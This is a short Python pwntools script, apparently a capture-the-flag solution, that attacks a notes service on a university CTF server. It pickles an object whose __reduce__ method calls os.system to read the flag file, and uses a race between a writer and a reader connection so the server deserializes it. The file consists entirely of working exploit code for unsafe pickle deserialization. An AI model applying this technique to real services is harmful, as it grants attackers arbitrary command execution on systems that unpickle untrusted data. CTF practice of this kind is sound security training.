import pickle
import pwn
import os

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23653

class Exploit:
    def __reduce__(self):
        return (os.system, ('cat home/ctf/flag',))

writer = pwn.remote(SERVER, PORT)
reader = pwn.remote(SERVER, PORT)

writer.recvuntil(b'Username: ')
writer.sendline(b'usr')
writer.recvuntil(b'>>> ')
writer.sendline(b'1')
writer.recvuntil(b'>>> ')
writer.sendline(b'1')
writer.recvuntil(b'note_name: ')
writer.sendline(b'test')

reader.recvuntil(b'Username: ')
reader.sendline(b'usr')
reader.recvuntil(b'>>> ')
reader.sendline(b'0')
reader.recvuntil(b'>>> ')
reader.sendline(b'0')

writer.recvuntil(b'note_content: ')
writer.sendline(pickle.dumps(Exploit()) + b'\n')
writer.close()

reader.recvuntil(b'note_name: ')
reader.sendline(b'test')

print(reader.recvall())
reader.close()